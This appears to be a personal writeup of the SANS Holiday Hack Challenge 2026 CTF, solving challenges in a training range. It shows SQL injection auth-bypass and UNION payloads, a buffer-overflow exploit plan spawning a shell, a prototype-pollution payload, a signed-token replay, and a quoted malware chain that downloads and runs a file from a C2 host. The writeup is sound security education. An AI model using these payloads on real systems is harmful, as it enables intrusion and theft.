# SANS Holiday Hack Challenge 2026 — The Pyramid on the Ice

My writeup for SANS's 2026 Holiday Hack Challenge, a free global cybersecurity CTF running through January 5, 2027.

**Spoiler warning:** this repo fills in as I work through the challenges — spoilers ahead for anything already solved below.

## Challenge Info

- **Format:** story-driven CTF with an in-game world, NPCs, and a mix of hands-on technical challenges and mini-games.
- **Skills covered this year:** AI/ML security, cloud security, web apps, reverse engineering (per SANS's announcement), plus a dedicated track around a real, actively-exploited IIS/ASP.NET vulnerability ("NemesIIS").
- **Contest deadline:** January 5, 2027 (the cyber range itself stays open year-round after that).
- **Portal:** https://sans.org/HolidayHack

## Progress

(writeup fills in as challenges are solved)

### Orientation ✅
- Met NPC Jingle Ringford and the `north.pole` "HumanCHECK" terminal — a parody CAPTCHA/human-verification puzzle styled exactly like a real "Verify you are human" check (checkbox + "select all images with a human" grid). Solved it the honest way — by hand — since it's a real bot-check UI pattern regardless of being in a game.

![Orientation area — Jingle Ringford, the SANS snowman, and a mysterious odometer sign reading "DO NOT RESET"](images/orientation-01.png)

### SQL Injection ✅
**Setup:** Sparkle Redberry in the Antechamber needs help — Angel and Tinsel are locked out of the **North Pole Task Tracker**, a to-do list web app, and she wants both of their to-do lists recovered.

**Step 1 — the login form filters input, but not everywhere.**
The login form (`/login`) validates both the username and password fields against `^[a-zA-Z0-9]*$` server-side — any quote, space, or symbol gets rejected outright with *"Only alphanumeric usernames are allowed."* Classic quote-breakout injection is a dead end here.

The page's own JavaScript (visible in the response HTML) pointed at a couple of other surfaces worth poking: a `/check-username` endpoint used for live availability checks on the signup page, and the signup form's `invite_code` field, which has **no client-side validation at all**. Neither turned out to be the way in — `/check-username` appears to be safely parameterized, and the invite-code table was simply empty — but testing them along the way is what narrowed things down.

**Step 2 — the real crack: a raw POST bypassing the browser's own filtering.**
Submitting a request directly (not through the form, so nothing gets pre-filtered) with a clean alphanumeric username but a password containing a single quote:

```
POST /login
username=angel&password='
```

returned **`Database error: incomplete input`** — a raw SQLite syntax error. That confirms the password value is dropped straight into the query unescaped, even though the login *page* pretends otherwise.

**Step 3 — classic auth bypass.**
Both fields are capped at 20 characters server-side too, so the payload has to be short. This fits:

```
username = angel
password = ' OR '1'='1
```

The query is almost certainly built like:
```sql
SELECT * FROM users WHERE username = '{username}' AND password = '{password}'
```
which becomes:
```sql
...WHERE username = 'angel' AND password = '' OR '1'='1'
```
Because `OR` has lower precedence than `AND`, this parses as `(username='angel' AND password='') OR ('1'='1')` — and `'1'='1'` is always true, so the whole WHERE clause is always true regardless of the real password. The server responded with an **opaque redirect** (a sure sign of a successful login) straight into the todo dashboard, logged in as `user_id=1` ("Angel").

**Step 4 — a second injection point: the search box.**
The todo page has a live search feature hitting `/api/todo?search=...`. Throwing a single quote at it leaked the query shape directly in the error message:

```
Database error: unrecognized token: "' ORDER BY item_order ASC"
```

So the query is roughly:
```sql
SELECT ... FROM <table> WHERE user_id = ? AND item LIKE '%{search}%' ORDER BY item_order ASC
```

**Step 5 — figuring out the schema blind.**
Using `UNION SELECT` to find the column count (4 columns worked: `UNION SELECT 1,2,3,4-- `), then querying SQLite's own schema table to find real table names (the ORM pattern made "todos" a reasonable guess — it was wrong):

```sql
' UNION SELECT rowid, 0, name, 0 FROM sqlite_master WHERE type='table'-- 
```

revealed tables `users`, `sqlite_sequence`, `todo` (singular!), `sessions`, `hhc_completion`.

**Step 6 — pulling both to-do lists at once.**
With the real table name and the column order worked out (`id, user_id, item, item_order`), one UNION query pulled every row regardless of which user is logged in:

```sql
zzz' UNION SELECT id, user_id, item, item_order FROM todo-- 
```

That returned both Angel's (`user_id=1`) and Tinsel's (`user_id=2`) full lists in a single response — including Tinsel's last item, which was the flag itself:

```
URGENT before Christmas Eve -- confirm delivery. HHC{y0u_f0und_s0m30n3_3ls3s_t0d0_l1st}
```

The response also carried an `X-HHC-Completion: true` header, confirming the objective as solved.

**Takeaway:** the front-end login form's input filtering created a false sense of security — the real validation gap was in a field (search) and an endpoint (raw POST) that bypassed the UI entirely. Classic lesson: client-side (and even some server-side) filtering on one code path doesn't mean every code path touching the database is safe.

### Holiday Hack Hero ✅
**Setup:** Noel Boetie, stage manager for the Castle Approach festival, needs the finale cleared, but *"the finale... is charted so fast that no pair of hands at the North Pole can keep up."* Talking to him unlocks a hint literally called **"Tireless Hands"** — about as direct a nudge toward automation as a CTF gets.

**The game:** a Guitar-Hero-style rhythm game (Phaser 3 + Tone.js) called "Winter Oveland - But Harder" (Expert difficulty, 105 BPM, ~80 seconds long), with 5 lanes (A/S/D/F/G) plus a spacebar lane, and a strict **95% accuracy requirement** to pass.

**Reconnaissance — reading the game's own source instead of grinding it by hand:**
The game loads its assets as plain scripts (`beatmaps.js`, `game-common.js`, `game.js`), all fetchable and readable directly:

- `beatmaps.js` defines the song list and loads the actual note chart (`assets/charts/Winter Oveland Hard.chart`) into `window.beatmapLibrary.winter_oveland_hard.notes` — a plain array of `[timeMs, lane]` pairs. **The entire chart is sitting in a global variable before a single note has scrolled past.**
- `game-common.js` defines the hit-timing constants: `perfectWindow: 35ms`, `greatWindow: 80ms`, `goodWindow: 130ms`, and `audioOffset: 250` (a fixed visual/hit-timing compensation).
- `game.js` defines `GameScene.onKeyPress(lane)` — the exact function that runs when a key is pressed, which finds the closest unhit note in that lane and scores it. Critically, it's a **regular method on a Phaser scene object reachable via `window.game.scene.getScene('GameScene')`** — nothing stops calling it directly from the console instead of dispatching real keyboard events.

**The exploit — a scripted "tireless hands" auto-player:**
With the full note chart, the exact hit windows, and direct access to the scoring function, the browser console can play the song perfectly:

```js
const scene = game.scene.getScene('GameScene');
const notes = beatmapLibrary.winter_oveland_hard.notes.slice().sort((a,b) => a[0]-b[0]);
const audioOffset = 250;

(async function run() {
  while (!(typeof gameState !== 'undefined' && gameState.isPlaying && gameState.startTime)) {
    await new Promise(r => setTimeout(r, 10));
  }
  const startTime = gameState.startTime;
  let idx = 0;
  function tick() {
    if (!gameState.isPlaying) return;
    const ct = scene.time.now - startTime;
    while (idx < notes.length && (notes[idx][0] - audioOffset) <= ct) {
      scene.onKeyPress(notes[idx][1]);
      idx++;
    }
    if (idx < notes.length) requestAnimationFrame(tick);
  }
  requestAnimationFrame(tick);
})();
```

This waits for the song to actually start, then on every animation frame fires `onKeyPress` for every note whose time has arrived — timed against the game's own internal clock, so it can't drift out of sync the way a human's reflexes (or a fixed-delay script) would.

**Gotcha #1 — a sneaky scoping bug:** the game's `gameState` object is declared with `let` in a plain (non-module) script, so it's a normal global *identifier* but **not** a property of `window`. A first attempt that checked `window.gameState` instead of bare `gameState` silently never started (the condition was always `false`), and the run quietly racked up misses with nothing happening. Lesson: not everything you'd expect on `window` actually ends up there.

**Gotcha #2 — a false shortcut that got caught:** before running the real auto-player, I tried just forging a perfect score directly against the scoring API (`/api/session/submit-score` / `/api/session/complete-challenge`) without playing at all. The submit endpoint accepted it quietly, but completion was refused:
```json
{"error": "Insufficient gameplay data", "hint": "Did you actually play through the song?", "success": false}
```
So the server does check that real time elapsed between starting and finishing the song — a legitimate (if automated) playthrough was necessary, not just a forged result.

**Result:** 344 perfect + 47 great + 2 good out of 402 notes, only 9 misses (all in the first ~1.5s, from the real-world round-trip delay of injecting the script right as the countdown ended) — **97.8% accuracy**, comfortably over the 95% bar, S-rank, score 42,125:
```json
{"accuracy":97.76,"challenge_completed":true,"duration":80.3,"message":"Challenge completed. Great work!","success":true}
```

**Takeaway:** the challenge telegraphs its own solution ("no pair of hands... can keep up", a hint called "Tireless Hands") — the intended path is recognizing that client-side game logic, timing data, and scoring functions are all just JavaScript sitting in the page, inspectable and callable directly, rather than trying to out-react a 35ms perfect-hit window by hand.

### Reversing Introduction ✅
**Setup:** Poinsettia McMittens in the Grand Gallery is guarding a "diagnostic program" the dig crew pulled off an old console — a 9-step guided walkthrough of a real 32-bit ELF binary inside a browser-based "Ghidra Binary Analysis Learning Platform" (tabs for Info / Decompilation / Decompiled Map / Strings, a function picker + Load button, and a per-step answer box).

**Tracing the dispatch logic:**
`main()` reads a number from stdin via `fgets` + `atoi` and passes it to `func_choice()`. That function special-cases `0` (just returns, no debug path) and otherwise runs the input through `func_math_operation()`:
```c
int func_math_operation(int param_1) {
  return param_1 % 0x2a;   // modulo 42
}
```
The result of that modulo is then dispatched: `0` → `func_debug()` (a hidden path not shown on the visible menu), `1` → `func_information()`, `2` → `func_scan_hw_changes()`, anything else → "Invalid choice."

Since the check is `result == 0` and the result is `input % 42`, **any multiple of 42** unlocks the hidden debug menu — entering `42` itself is the simplest trigger.

**Following the hidden path — the real bug:**
`func_debug()` prints its own menu ("1. Information", "2. Block Verification", "0. Exit") and dispatches option `2` to `func_block_verification()`, which is where the actual vulnerability lives:
```c
undefined4 func_block_verification(void)
{
  char local_28c [512];
  char local_8c [132];

  puts("Enter Blocks to verify:");
  fgets(local_28c,0x200,_stdin);   // reads up to 512 bytes safely, with a bound
  strcpy(local_8c,local_28c);      // then copies that WHOLE string into a 132-byte buffer — no bound at all
  printf("Verifying block: %s\n",local_8c);
  sleep(1);
  puts("Block verification complete. Block is valid.");
  return 0;
}
```
`fgets` itself is bounds-checked — it can't overflow its own 512-byte destination. The bug is one line later: `strcpy` blindly copies from the 512-byte buffer into the much smaller 132-byte one, with nothing stopping an input between 133 and 511 bytes from overflowing `local_8c` and smashing whatever sits past it on the stack — a textbook stack buffer overflow, and the setup for the next objective.

**Takeaway:** the whole chain is a guided lesson in reading decompiled C for *intent* rather than just syntax — a modulo check that looks like simple input validation is actually a disguised backdoor trigger, and a function that reads input safely can still hand that same input to a second function that doesn't check anything at all. The vulnerability was never in the `fgets` call; it was in trusting the buffer it filled.

**Steps answered:** compiler string (`GCC: (Ubuntu 9.4.0-1ubuntu1~20.04.2) 9.4.0`) → dispatch function (`func_choice`) → the math operation (`modulo`) → the secret trigger value (`42`) → the hidden function it unlocks (`func_debug`) → the function behind its "Block Verification" option (`func_block_verification`) → the larger of its two buffers (`512`) → the unsafe copy function (`strcpy`) → the actual overflowed destination buffer's size (`132`).

### Buffer Overflow ✅
**Setup:** Ginger Breddie points to a standalone "Buffer Overflow Learning Platform" — a guided 9-step pwntools exploitation environment running against a downloaded copy of the same binary from Reversing Introduction (`target_binary`, 32-bit ELF, i386, not stripped). An in-browser Exploit Editor runs Python/pwntools scripts directly against the binary (as a local sandboxed process) and an attached GDB panel captures register state on crash. The goal: turn the `strcpy` overflow in `func_block_verification` into actual code execution.

**Binary analysis (static, via objdump/readelf against the downloaded copy):**
- No stack canary, no PIE (fixed addresses every run), and the stack segment is marked `RWE` — NX is disabled, so shellcode placed on the stack will execute.
- The real destination buffer sits at `[ebp-0x88]` (136 bytes below the frame base) — 132 bytes of actual buffer, followed by 4 bytes of saved `ebx` and 4 bytes of saved `ebp`, for **140 bytes before reaching the saved return address**.
- An unused function, `func_trampoline`, contains a deliberately-placed `jmp esp` instruction at `0x08049220` (the function's entry point is `0x08049213`, three instructions earlier — jumping there instead would run its prologue first and shift the stack, so the gadget's *exact* instruction address matters).

**Live confirmation, step by step:**
1. **Reach the vulnerable function:** scripted the menu navigation (`42` → unlocks the hidden debug menu via `42 % 42 == 0` → option `2` → `func_block_verification`'s "Enter Blocks to verify:" prompt).
2. **Trigger the crash:** sent 200 bytes of `'A'` — confirmed `SIGSEGV`, with GDB showing `eip = 0x41414141`, proving full control over the instruction pointer.
3. **Find the exact offset to EIP:** replaced the flat `'A'*200` with pwntools' `cyclic(200)` (a De Bruijn pattern where every 4-byte window is unique). GDB reported the crash at `eip = 0x6261616b`; `cyclic_find(0x6261616b)` → **140** — matching the static analysis exactly.
4. **Find the offset to ESP:** read the 4 bytes stored *at* the address `esp` pointed to in the GDB stack dump (`0x6261616c`, not `esp`'s own address — `esp` holds a pointer, not a pattern value); `cyclic_find(0x6261616c)` → **144**, confirming where the CPU lands the instant a `jmp esp` executes.
5. **Final payload:** `b'A' * 140` (padding to the return address) + `p32(0x08049220)` (overwrite the return address with the `jmp esp` gadget) + `asm(shellcraft.sh())` (shellcode placed right after, landing exactly at offset 144, where `esp` points post-`ret`).

**Result:** the function's `ret` executed `jmp esp` instead of crashing, landed directly on the shellcode, and spawned an interactive shell — "Shell Access Granted!"

**Takeaway:** the decompiler's declared buffer size (`132`) and the true offset to the return address (`140`) are two different numbers, and the gap between them (saved `ebx` + saved `ebp`) is exactly the kind of detail that trips up a payload built from source-level assumptions alone — the De Bruijn pattern plus a live crash is what actually nails it down. The unused `func_trampoline` function wasn't incidental either: a `jmp esp` with no legitimate caller, sitting in an otherwise unreachable function, is the classic signature of a deliberately placed return-to-stack gadget in a teaching binary with NX disabled.

### The Shared Responsibility Sorting Game ✅
**Setup:** Ribb Bonbowford in Castle Approach runs "Cloud Trail" — a standalone Oregon-Trail-styled browser game (`sorting.2026.holidayhackchallenge.com`) that teaches the cloud shared-responsibility model. You pick a deployment model, make a small budget-constrained set of pre-journey investment decisions, then play 12 rounds of incident-response scenarios where the only task is to correctly identify **who owns the fix** — you (the customer) or the CSP (cloud service provider).

**Deployment model:** chose **SaaS** (the "Easy" track — "Low control, CSP-heavy responsibility, higher cost"). The other two options were PaaS (Medium — balanced control/responsibility) and IaaS (Hard — high control, high responsibility, lower cost). The model picked changes which rounds' "correct" answers favor the CSP vs. the customer: the heavier the CSP's slice (SaaS), the more infrastructure-layer incidents resolve to "CSP handles it," while configuration/data/identity incidents are *always* the customer's regardless of model.

**Pre-journey investments** ($1000 budget, SaaS tier): 1 developer (default) + 1 security engineer ($120), cloud fundamentals training ($70), incident response training ($70), a secrets manager ($100), and IR playbooks ($50) — left $510 unspent. Secure-coding training and SAST/DAST were greyed out ("No custom app code" — not applicable to a no-code SaaS tier), and CI/CD pipeline and patch management showed as CSP-provided by default.

**The 12 rounds — one clean rule emerged across every scenario:** regardless of SaaS/PaaS/IaaS, **physical and network infrastructure is always the CSP's job**, and **configuration, identity/access, secrets, data classification, compliance evidence, and endpoint/device security are always the customer's job** — the deployment model shifts *how much infrastructure* the CSP covers, but never who owns the pieces that remain the customer's by nature:

| # | Incident | Correct owner | Why |
|---|---|---|---|
| 1 | SaaS security settings (IP allowlist, session timeout) reverted after a platform update | **Customer** | Configuration is always yours to monitor and re-apply, even when the provider's own update is what broke it |
| 2 | Attempted physical break-in at a CSP data center | **CSP** | Physical data-center security is 100% the provider's domain in every model |
| 3 | Over-permissive admin-level IAM service account found in an audit | **Customer** | IAM configuration — least privilege, role scoping — is always the customer's; the CSP only supplies the tooling |
| 4 | Mandatory maintenance window / patch on a managed (PaaS) database | **CSP** | Managed-service infrastructure patching is the provider's job; this flips to the customer only on raw IaaS |
| 5 | Volumetric 50x DDoS traffic spike | **CSP** | Network-level DDoS mitigation operates at the infrastructure layer the CSP controls |
| 6 | Surprise regulator audit requesting access logs / encryption / IR docs | **Customer** | Compliance and governance evidence over your own data and operations is always yours to produce |
| 7 | Backdoored third-party marketplace plugin with broad API access | **Customer** | You chose to install it and grant its permissions — vetting and managing integrations is on you |
| 8 | Developer accidentally committed API keys/DB credentials to public GitHub | **Customer** | Secrets management is always the customer's — never store credentials in code regardless of deployment model |
| 9 | Regulated PII found stored in an uncertified SaaS collaboration tool | **Customer** | Data classification and deciding where data lives is always the customer's call |
| 10 | 12 former employees (2 admins) still had active accounts 6 months after leaving | **Customer** | User lifecycle management — provisioning/deprovisioning — is always the customer's, even in SaaS |
| 11 | Cloud audit logging found disabled for 3 months (cost-cutting) | **Customer** | Enabling and configuring audit logging is always the customer's responsibility |
| 12 | Employee laptop infected with an infostealer, stolen SaaS session cookies used to access the cloud environment | **Customer** | Endpoint/device security is always the customer's — the CSP has no visibility into or control over employee hardware |

**Result:** 12/12 correct assignments, **"YOU WIN!"**

**Takeaway:** the game's real lesson isn't a list of facts to memorize but a single filter to apply under pressure: ask "does this depend on which service model we picked, or would it be true no matter what?" Physical buildings and network backbones are the provider's no matter what you buy. Your own configuration, credentials, identities, and data are yours no matter how much the provider manages for you — "someone else runs my servers" was never the same claim as "someone else is responsible for how I use them."

### Santa's Game of Ice ✅
**Setup:** Chimney Scissorsticks in the Pyramid room runs a standalone Conway's-Game-of-Life puzzle (`santas-ice.2026.holidayhackchallenge.com`), themed as an "Ice Field" of 16×13 cells with the classic B3/S23 rule (open water freezes with exactly 3 neighbors; an Ice Block survives with 2–3, otherwise melts). Each assignment hands you a fixed starting pattern plus a small 5×5 "Winter Magic Reach" — the only region where you may propose a single cell flip (freeze or melt) before each "Frost Pulse" advances the whole board one generation.

**Part 1 — training, "Relight the Toyshop":** the field has a protected "Toyshop Glow" zone that must contain exactly 4 living cells (lighting 4 toyshop bulbs) while the rest of the board reaches a genuinely **settled** (unchanging) state by Frost Pulse 7. The starting pattern hides two vertical blinkers (3-cell oscillators) that never stop changing on their own, plus an L-tromino sitting just outside the Reach that evolves into a stable 2×2 block inside the Glow zone after one pulse — that block is what lights the bulbs. I pulled the exact grid state via the page's DOM (`.field-cell[data-x][data-y]` + `aria-label`, since the board render is skewed/non-affine and pixel-clicking was unreliable), reproduced the rule in a small Python simulator, and brute-force-searched Winter Magic placements. Freezing **(5,4)** on Pulse 1 and **(7,6)** on Pulse 3 collapses both blinkers into a clean, stable 2×2 block at (7,7)/(7,8)/(8,7)/(8,8) by Pulse 7 — 4 lights lit, field settled, using only 2 of the 5 allowed changes.

**Part 2 — the real assignment, "Clear the Toyshop Entrance" (theme: *Turning Silver into Gold*):** a separate, isolated 4-cell "Protected Toyshop entrance" diamond sits far across the board (columns 13–15) and must end up fully melted, with the whole field settled, within 16 Frost Pulses. Simulating the unmodified board showed the entrance clears itself naturally by Pulse 21 — too slow — so I searched for Reach-region nudges that accelerate the chain reaction across the gap. **Freezing (6,8) on Pulse 5 and (7,5) on Pulse 8** (2 Winter Magic Changes) was enough to cascade the whole board to total extinction — including the entrance — by Pulse 16: Gold-efficiency clear.

But the assignment's third objective, "**Confirm Santa's suspicions**," explicitly requires something else: *"Have completed work that earned Silver Star efficiency officially recorded as Gold."* That's not a puzzle-solving objective — it's a prompt to find the race condition baked into this training microservice.

**The exploit:** opening the dev console and inspecting the site's own `fetch()` calls showed the client talks to a small JSON API — `POST /api/attempts/{id}/pulse`, `/qualify`, `/official-record`, `/restart` — each guarded by a CSRF token and an optimistic-concurrency `revision` counter. Calling `/qualify` on a completed attempt returns a signed, compressed token (`itsdangerous`-style: `<empty>.<zlib+base64 payload>.<signature>`) containing `{player_id, assignment, fixture_version, ruleset, objective_outcome, grade, nonce, expires_at}` — and critically, **that payload never includes the `attempt_id` it was issued for.** `/official-record` validates the signature, checks the nonce hasn't been consumed and the attempt itself is genuinely "qualified," but never cross-checks that the proof's grade actually matches *this* attempt's edit count.

So: I solved the entrance puzzle twice — once "for real" with 5 Winter Magic Changes (genuine Silver), and once cheaply with my 2-change Gold solution on a disposable sibling attempt (never submitted to its own record). I then took the **fresh, unconsumed Gold proof** from the cheap attempt and POSTed it straight to the Silver attempt's `/official-record` endpoint. The server accepted it:

> *"Congratulations! You've confirmed Santa's suspicion. An Official Record now shows a Gold star for work that earned a Silver star."*

The response even logs the contradiction itself (`"official_record_grade_history_mismatch"`, `"history_grade":"Silver"`, `"official_grade":"Gold"`) — Workshop Integrity confirmed the forgery server-side, which is exactly the point: Santa's suspicion that "the Toyshop's Official Records do not always match the work that was actually performed" was correct, and I'm the one who proved it.

**Takeaway:** a signed token is only as trustworthy as everything it *doesn't* say. The grade proof was cryptographically valid and genuinely unconsumed — nothing about the signature was forged — but because it was signed over "this player, this assignment, this grade" instead of "this specific attempt, this specific edit count," it was fully transferable between any two attempts of the same assignment. The fix is the same lesson as the Sorting Game, just from the builder's side: an authorization check that verifies *a* credential is valid is not the same as verifying it's valid *for the thing you're about to do with it* — the missing binding (attempt_id inside the signed payload) is the whole vulnerability.

### CLI Whetstone ✅
**Setup:** Bubble Lightington in the Passageway runs a standalone `find`-command bot-battle mini-game ("The Stone's Trial," `whetstone.2026.holidayhackchallenge.com`). Each attempt is a fresh 12-question timed quiz against two AI predictor bots, "Augur" and "Echo": every question shows a partially-blanked `find` command and a short plain-English description of what it should do, with 5 shuffled multiple-choice options to complete it. To pass you must answer at least 9 of 12 correctly **and** finish with strictly more points than *both* bots — a tie with either bot doesn't count, and each question awards a base point plus a speed bonus (faster correct answers score more), so the bots' own answer speed is part of the challenge, not just your accuracy.

**The questions** draw from a fixed pool of `find`-flag fundamentals — enough repeats appear across attempts that the answer key becomes fully learnable:

| Question pattern | Correct flag |
|---|---|
| `find . -name 'src' -type ___` — directories named `src` | `d` |
| `find /etc -name 'config.json'` — search by exact filename | `-name` |
| `find . ___ '*.py'` — locate Python source files | `-name` |
| `find . -name '*.tmp' ___` — null-separated output for `xargs -0` | `-print0` |
| `find . -name '*.txt' ___` — default stdout behavior | `-print` |
| `find . -type d ___` / `find /tmp -type f ___` — empty files/dirs to clean up | `-empty` |
| `find /tmp -type f ___` — `ls -dils`-style output with inode/blocks | `-ls` |
| `find . ___ 'readme*'` — case-insensitive README search | `-iname` |
| `find /usr/bin -type ___` — symbolic links | `l` |
| `find /var/log -type ___` — regular files only (not dirs/links) | `f` |

**The real obstacle wasn't the quiz — it was the race.** Getting every answer right is necessary but not sufficient: both bots also answer correctly almost every time, and their speed-bonus rolls vary enough that a 100%-accurate run can still lose on points alone. Several full attempts landed at 11/12 or even a clean 12/12 correct while still finishing a few points behind the leading bot ("NOT SHARP YET"). The winning run finally combined full accuracy with consistently fast answers (most under ~6 seconds, several 1st-place +5 bonuses in a row) to pull ahead of both bots by the final question.

**Result:** 12/12 correct, 42 points — beat Echo (41) and Augur (23). *"SHARP AS A NEW ICICLE — The stone says you're sharp."*

**Takeaway:** this objective quietly tests two different skills at once, and it's easy to over-focus on just the first one. Knowing `find`'s flags cold (`-name` vs `-iname`, `-print` vs `-print0`, `-type f/d/l`, `-empty`, `-ls`) is table stakes — but the actual win condition is a relative one, against opponents who are also usually right. The fix wasn't "get smarter," it was "get faster at being right": pre-memorizing the answer pool so there was zero think-time left standing between reading the question and clicking the answer, since on a tie-breaking scoreboard, correct-but-slow is functionally the same as wrong.

### 5n4ck3y ✅
**Setup:** Fitzy Shortstack in the Grand Gallery is staking out **5n4ck3y** — the AND!XOR DEF CON badge-vending machine (standalone app `snackey.2026.holidayhackchallenge.com`), "a vending machine with opinions" that would rather *not* dispense snacks. Its front panel is a hex keypad (0–9, A–F, plus `↵` enter and `⌫` clear), a fixed-width LED display, and two indicator lamps. Fitzy explains an elf dropped a vend ticket, and a draft from the doorway blew it into the next room.

**Part 1 — find the ticket and read the panel's Morse:** the dropped item, a **Crumpled 5N4CK3Y Ticket**, had fluttered into the Antechamber. The game's world is DOM-rendered, so rather than pixel-hunting I enumerated the room's sprites directly (`.ent.type-item.item-snackeyTicket` / `.item-clicker.snackeyTicket`), found it pinned against the top wall behind the toolbar, and dispatched a full pointer+click sequence on the element to pick it up. The ticket reads *"ADMIT ONE, ONE (1) FREE VEND"* with **1337** scrawled across it in blue marker. Punching `1337` into the panel returns `ACCESS GRANTED` — but the machine **doesn't print the code**: per the "It's Not Silent" hint, it keys a *service flag* out in **Morse** on its lamp and a sidetone (PARIS timing, 13 WPM) and leaves you to copy it. Reading the panel's client logic (`core/machine.js` → `code 1 = flag`, keyed via `core/morse.js`) gave the transmitted flag directly: **`y0ur4h4ck3rh4rry`**.

**Part 2 — the maintenance console (prototype pollution):** a separate **5n4ck3y Maintenance** terminal in the Grand Gallery (`snackey-console.2026.holidayhackchallenge.com`) is powered down and asks for "the service flag displayed by the machine's front panel." Entering `y0ur4h4ck3rh4rry` authenticates a **guest** session. The console has a **Badge Vault (ADMIN ONLY)** that dispenses the machine's vend code but checks an `isAdmin` flag the guest session doesn't have, and a **Machine Preferences** box that *"deep-merges this JSON into its live configuration with `POST /api/config`."* The page even spells out the "Borrowed Privilege" hint: *"where else can a property come from if an object doesn't define it itself?"* — classic **prototype pollution**. Saving preferences of `{"__proto__":{"isAdmin":true}}` makes the server recursively merge `__proto__` into `Object.prototype`, so the guest session's `isAdmin` lookup now resolves to `true` up the prototype chain. Re-checking vault access flips it to **UNLOCKED**: *"VAULT OPEN — administrative override accepted."*

**The vend code** handed back was **8675309** (867-5309 / *Jenny*). Punching that into the panel returns the `vend` action — `VENDING`, badge dispensed — and the server grants `termSnackey_vend_completed`. With both halves done (`termSnackey_flag_completed` + `termSnackey_vend_completed`), `objSnackey_completed` fired and the objective is checked off.

**Takeaway:** two separate lessons bolted onto one snack machine. The front panel hides its payload in plain sight — the flag is never in the DOM text or an API body, only in the *timing* of a blinking lamp, so "there's no code on screen" doesn't mean there's no code. The console is a textbook prototype-pollution sink: it took an attacker-controlled key (`__proto__`) in a recursive deep-merge and let it rewrite `Object.prototype`, so a `role`-based check (`session.isAdmin`) that trusts inherited properties was trivially bypassed. The fix is the one the console states on cracking: never recursively merge untrusted keys like `__proto__`/`constructor`/`prototype` into objects — use a null-prototype target, an allow-list of keys, or `Map`.

### Cold Trail ✅
**Setup:** Bow Ninecandle in the Antechamber runs a simulated **North Pole SOC portal** ("NP-SOC," a Microsoft Defender XDR look-alike at `gatexor.2026.holidayhackchallenge.com` → a per-player `coldtrail-*.gx.holidayhackchallenge.com` instance). It's a 19-objective (2000-point) blue-team investigation: a 7-step analyst onboarding on a benign daily-triage queue, then a 12-step live-intrusion hunt across two incidents (ClickFix compromise → full domain compromise and research exfiltration), ending in four containment actions. The whole SOC is driven by a clean JSON API (`/api/devices`, `/api/devices/{id}/timeline`, `/api/alerts`, `/api/alerts/{id}`, `/api/incidents`, `/api/actions`, `/api/challenge/{submit,progress,objectives}`), so I pulled evidence directly from the API and cross-checked it against the incident graph and device timelines rather than hand-clicking every blade.

**Analyst onboarding (7):** total devices in the estate = **154**; primary DC `np-dc-01` private IP = **10.10.2.10**; the PsExec lateral-movement event on `np-it-01` maps to **T1021.002** (SMB/Windows Admin Shares); the Medium PowerShell alert ran **Invoke-WinterPatch.ps1** under account **pminstix** (a benign scheduled patch job); the daily-triage incident's low-reputation connection went to **104.18.32.77** (a legitimate seasonal e-card site). All four daily alerts were sanctioned activity, so I resolved the incident as a **False positive** — which is exactly when Defender correlated the *real* high-severity, multi-stage intrusion and unlocked the investigation.

**The intrusion (How they got in →):** A **ClickFix** phishing lure tricked elf **wopenslae** into pasting a RunMRU command. Decoding it peeled back three layers — PowerShell `-EncodedCommand` (UTF-16LE Base64) → an inner `FromBase64String` → the C2 host:
```
powershell -EncodedCommand <b64> → $h=[Convert]::FromBase64String('ZnJvc3RsaW5rLWNkbi5wbGFuZXRmcm9zdC5pY3U=')
  → curl https://$h/cdn/v2/blob -OutFile blob → move blob WebView2Host.exe → start WebView2Host.exe
```
That staged the malicious agent **WebView2Host.exe**, which phones home to **frostlink-cdn.planetfrost.icu**.

**Digging deeper / what they came for:** From the `np-wks-pz` foothold the operator dumped LSASS, ran SAMR/LDAP recon against the **Domain Admins** group, and zeroed in on the privileged account **adm-evergreen**. They abused **AD CS ESC1** (a cert request with `SAN:upn=adm-evergreen`) to become that account, then ran a **DCSync** to replicate **krbtgt** (enabling a Golden Ticket), and planted a backdoor by adding the service account **svc-telemetry** to Domain Admins. The objective all along was the pyramid research staged and exfiltrated from **np-research-01** (HTTPS PUT to **185.143.223.47**).

**Shutting it down (4 response actions):** approved the Action Center remediations to **isolate np-wks-pz**, **isolate np-research-01**, and **disable svc-telemetry**, and added a **Block indicator** on the exfil address **185.143.223.47** from the incident graph (Actions → Add Indicator → Block). Final badge answer (the recovered C2 from the decode chain): **`frostlink-cdn.planetfrost.icu`**. Culprit: **Jack Frost**.

**Takeaway:** this is a pure detection-and-response exercise, and the lesson is reading the *shape* of an attack, not any one alert. The onboarding deliberately trains you to close benign noise as a false positive — the same muscle that, turned on the real incident, lets you walk the kill chain end to end: phishing (ClickFix) → execution/C2 → credential theft → recon → privilege escalation (ESC1) → domain dominance (DCSync/Golden Ticket) → persistence (backdoor admin) → collection and exfiltration. Every "answer" was an IOC or TTP already present in the telemetry; the work was correlating LSASS access, LDAP/SAMR recon, a cert request, and a DCSync into one story and naming the pivot points (foothold user, agent, C2, target account, krbtgt, exfil host) precisely.

### 3D Printer ✅
**Setup:** Piney Sappington in the Subterranean Chamber runs **HomeForge** (`printer.2026.holidayhackchallenge.com`), an industrial print-farm manager whose cluster won't stop printing. The goal is the **EMERGENCY STOP**, which lives behind an admin panel that is itself behind **two-factor**. Piney's hint ("Watch and Listen"): *"A hidden device might have its own camera feed, and whatever passes over its wires can be captured. Between what you see and what you capture, a credential is bound to show up."* The whole solve is a chain of three credentials, each unlocking the next.

**Recon.** The dashboard lists five devices (Printer1–4 + a stalled **MFA** unit whose live feed is blocked by "security policy SEC-448"). The API is `/api/<endpoint>/<device>` — I found `status`, `info`, `feed`, `print`, and crucially **`/api/devicelist`**, which leaks a *sixth, hidden device*: **`Maintenance`**. The control verbs `/api/abort` and `/api/pause` return `403 "command not allowed from this IP"` (the stop is genuinely gated to an internal IP / the authenticated server side), confirming the emergency stop has to come through the admin panel, not a direct API call. The `/changelog` page offers a firmware download (`/firmware/firmware_arm.1.2.4.bin`); `strings` on it yields the device config — Wi-Fi `OrbitalWorkshopWiFi` / `SuperSecret123`, printer IPs, and the fact that each unit runs a **Marlin**-based HTTP camera server (`PRINTER_VIDEO_STREAM`, `/api/feed`, port 8080).

**Credential 1 — "what you see" (the hidden camera feed).** The hidden `Maintenance` device *does* have a working feed: `/static/Maintenance.mp4` (the SEC-448 block only applies to MFA). Pulling frames from it shows a **sticky note on the desk**:
```
User: maintenance
Password: t3T9cBZ8X7vmh3JP
Note: Add to my password manager later
```
Those log into the **Maintenance Center** (`/maintenance`).

